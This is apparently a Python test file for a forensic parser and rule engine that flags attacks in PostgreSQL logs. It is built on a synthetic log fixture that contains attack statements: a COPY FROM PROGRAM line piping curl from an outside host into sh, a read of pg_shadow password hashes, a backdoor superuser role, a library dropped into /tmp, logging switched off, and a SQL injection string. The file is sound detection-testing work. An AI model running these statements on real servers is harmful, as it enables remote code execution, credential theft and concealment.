"""PostgreSQL server logs. Logs here are SYNTHETIC (made-up roles, addresses and statements in the default stderr layout; the statements follow
public attack write-ups and were never run). A real-sample check runs when ARGUS_PGLOG_SAMPLE names plaso's test_data/postgresql.log (downloaded
in CI with a pinned sha256, never committed); it is compared with the count and values plaso's own PostgreSQL parser test asserts."""
import hashlib
import os
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parents[2] / "packages" / "core")]
from argus_core.engine.classify import classify_head  # noqa: E402
from argus_core.engine.parsers import pglog as P  # noqa: E402
from argus_core.engine.pglog_rules import artifact, run_pglog  # noqa: E402
from argus_core.engine.results import Result  # noqa: E402


def ln(t, pid, rest, who="", tz="UTC"):
    return f"2026-06-01 {t} {tz} [{pid}] {who + ' ' if who else ''}{rest}\n"


LOG = (ln("10:00:00.000", 100, "LOG:  starting PostgreSQL 16.2 on x86_64-pc-linux-gnu, 64-bit")
       + ln("10:00:00.010", 100, 'LOG:  listening on IPv4 address "0.0.0.0", port 5432')
       + "".join(ln(f"10:01:0{i}.000", 200 + i, f"LOG:  connection received: host=203.0.113.40 port=5{i}000") +
                 ln(f"10:01:0{i}.100", 200 + i, 'FATAL:  password authentication failed for user "postgres"', "postgres@postgres") for i in range(6))
       + ln("10:02:00.000", 300, "LOG:  connection received: host=203.0.113.40 port=60000")
       + ln("10:02:00.100", 300, "LOG:  connection authorized: user=postgres database=postgres", "postgres@postgres")
       + ln("10:02:10.000", 300, "LOG:  statement: SELECT usename, passwd FROM pg_shadow;", "postgres@postgres")
       + ln("10:02:20.000", 300, "LOG:  statement: CREATE TABLE cmd_exec(cmd_output text);", "postgres@postgres")
       + ln("10:02:21.000", 300, "LOG:  statement: COPY cmd_exec FROM PROGRAM 'curl -s http://198.51.100.5/x | sh';", "postgres@postgres")
       + ln("10:02:30.000", 300, "LOG:  statement: ALTER ROLE backdoor WITH SUPERUSER LOGIN PASSWORD 'Hunter2SECRET';", "postgres@postgres")
       + ln("10:02:40.000", 300, "LOG:  statement: SELECT lo_export(16400, '/tmp/.x.so');", "postgres@postgres")
       + ln("10:02:50.000", 300, "LOG:  statement: ALTER SYSTEM SET log_statement = 'none';", "postgres@postgres")
       + ln("10:03:00.000", 301, "ERROR:  syntax error at or near \"'\" at character 40", "app@shop")
       + ln("10:03:00.000", 301, "STATEMENT:  SELECT * FROM items WHERE id = 1' OR '1'='1", "app@shop")
       + ln("10:04:00.000", 302, "LOG:  could not receive data from client: Connection reset by peer", "app@shop", tz="AEST"))


def run(text):
    a = artifact(P.parse(text))
    r = Result("ok", "t")
    run_pglog(r, a, "ev", "0" * 64)
    return a, r


def rules(r):
    return sorted((i.data["rule"], i.severity) for i in r.items if i.kind == "finding")


class Parse(unittest.TestCase):
    def test_detect(self):
        t = (b"2022-04-12 00:16:05.526 UTC [7755] LOG:  starting PostgreSQL 12.9 (Ubuntu 12.9-0ubuntu0.20.04.1) on x86_64-pc-linux-gnu, "
             b"compiled by gcc (Ubuntu 9.3.0-17ubuntu1~20.04) 9.3.0, 64-bit\n")                       # plaso's positive case
        self.assertEqual(classify_head(t, len(t))["evidence_type"], "postgresql_log")
        t = b"Jan 22 07:52:33 myhostname.myhost.com client[30840]: INFO No new content in image.dd.\n"  # plaso's negative case
        self.assertNotEqual(classify_head(t, len(t))["evidence_type"], "postgresql_log")

    def test_fields_and_redaction(self):
        k = P.parse(LOG)
        es = k["entries"]
        self.assertEqual((len(es), k["unmatched_lines"]), (25, 0))
        self.assertEqual((es[2]["kind"], es[2]["client"], es[3]["kind"], es[3]["auth_user"], es[3]["client"]),
                         ("connection", "203.0.113.40", "auth_failure", "postgres", "203.0.113.40"))           # client carried from the pid's connection line
        self.assertEqual((es[15]["kind"], es[15]["auth_user"]), ("authorized", "postgres"))
        self.assertTrue(es[18]["statement"].startswith("COPY cmd_exec FROM PROGRAM"))
        self.assertNotIn("Hunter2SECRET", repr(k))
        self.assertEqual((es[24]["time"], es[24]["time_zone"]), ("2026-06-01T10:04:00.000", "AEST"))


class Rules(unittest.TestCase):
    def test_rules(self):
        a, r = run(LOG)
        self.assertEqual(rules(r), [("pg_auth_failures", "medium"), ("pg_login_after_failures", "high"), ("pg_statement_config_tamper", "medium"),
                                    ("pg_statement_credential_access", "medium"), ("pg_statement_privilege_change", "high"),
                                    ("pg_statement_program_execution", "high"), ("pg_statement_server_file_access", "high")])
        cp = next(i for i in r.items if i.kind == "finding" and i.data["rule"] == "pg_statement_program_execution")
        self.assertEqual(cp.basis[0].locator, "line 19")
        self.assertNotIn("Hunter2SECRET", repr([(i.title, i.detail, i.data) for i in r.items]))
        kinds = [t.kind for t in r.timeline]
        self.assertEqual((kinds.count("pg.auth_failure"), kinds.count("pg.login"), kinds.count("pg.statement"), kinds.count("pg.start")), (6, 1, 5, 1))
        self.assertTrue(any("AEST" in w for w in r.warnings))
        self.assertIn("pg_listen_all", {i.data.get("artifact") for i in r.items if i.kind == "observation"})

    def test_sql_error_burst(self):
        t = "".join(ln(f"11:00:{i:02d}.000", 400, "ERROR:  unterminated quoted string at or near \"'x\"", "app@shop") for i in range(25))
        a, r = run(t)
        self.assertEqual(rules(r), [("pg_sql_error_burst", "medium")])

    def test_ordinary_is_quiet(self):
        t = "".join(ln(f"12:00:{i:02d}.000", 500, f"LOG:  statement: SELECT * FROM orders WHERE id = {i};", "app@shop") for i in range(20))
        t += ln("12:01:00.000", 501, "LOG:  statement: CREATE ROLE reporting NOSUPERUSER LOGIN PASSWORD 'x';", "admin@shop")
        a, r = run(t)
        self.assertEqual(rules(r), [])


class Catalog(unittest.TestCase):
    def test_every_statement_class_has_a_catalogued_rule(self):
        from argus_core.engine import rule_catalog as RC
        from argus_core.engine.pglog_rules import PATTERNS, SEV
        self.assertEqual(sorted(SEV), sorted(n for n, _ in PATTERNS))
        for c in SEV:
            self.assertIsNotNone(RC.lookup(f"pg_statement_{c}"), c)


class Adversarial(unittest.TestCase):
    def test_noise_and_long_statements(self):
        t = "        orphan continuation\n" + LOG + ln("13:00:00.000", 1, "LOG:  statement: " + "SELECT 1 " * 20000, "a@b") + ("\tmore\n" * 3000) + "\x00\xff\n"
        a, r = run(t)
        k = P.parse(t)
        self.assertGreaterEqual(k["unmatched_lines"], 2)
        self.assertTrue(all(len(e["message"]) <= 2000 and len(e["statement"] or "") <= P.MAX_MSG for e in k["entries"]))


class Reference(unittest.TestCase):
    def test_plaso_sample(self):
        p = os.environ.get("ARGUS_PGLOG_SAMPLE")
        if not p:
            self.skipTest("ARGUS_PGLOG_SAMPLE not set")
        data = Path(p).read_bytes()
        self.assertEqual(hashlib.sha256(data).hexdigest(), "5e08acd9c781e6307ceab082e8c339a3c5d096a85e7d8e43b81ccd5423888c70")
        self.assertEqual(classify_head(data[:2048], len(data))["evidence_type"], "postgresql_log")
        k = P.parse(data.decode("utf-8"))
        es = k["entries"]
        self.assertEqual((len(es), k["unmatched_lines"]), (20, 0))                                         # plaso: 20 event_data
        self.assertEqual((es[0]["pid"], es[0]["time"], es[0]["severity"], es[0]["user"]), ("7755", "2022-04-12T00:16:05.526Z", "LOG", None))   # plaso event 0
        self.assertTrue(es[0]["message"].startswith("starting PostgreSQL 12.9 (Ubuntu 12.9-0ubuntu0.20.04.1) on x86_64-pc-linux-gnu"))
        self.assertEqual((es[15]["message"], es[15]["pid"], es[15]["time"], es[15]["severity"], f"{es[15]['user']}@{es[15]['database']}"),     # plaso event 15
                         ('password authentication failed for user "postgres"', "9158", "2022-04-12T00:24:24.741Z", "FATAL", "postgres@postgres"))
        self.assertEqual(es[16]["message"], 'User "postgres" has no password assigned.\n        Connection matched pg_hba.conf line 96: '        # plaso event 16
                                            '"host    all             all             127.0.0.1/32            md5"')
        self.assertEqual((es[19]["message"], es[19]["pid"], es[19]["time"], es[19]["severity"], f"{es[19]['user']}@{es[19]['database']}"),     # plaso event 19
                         ("could not receive data from client: Connection reset by peer", "203851-1", "2022-07-15T23:04:27", "LOG", "user@databasename"))
        r = Result("ok", "t")
        run_pglog(r, artifact(k), "ev", "0" * 64)
        self.assertEqual(rules(r), [])                                                                    # two failures only: below the burst threshold


if __name__ == "__main__":
    unittest.main()
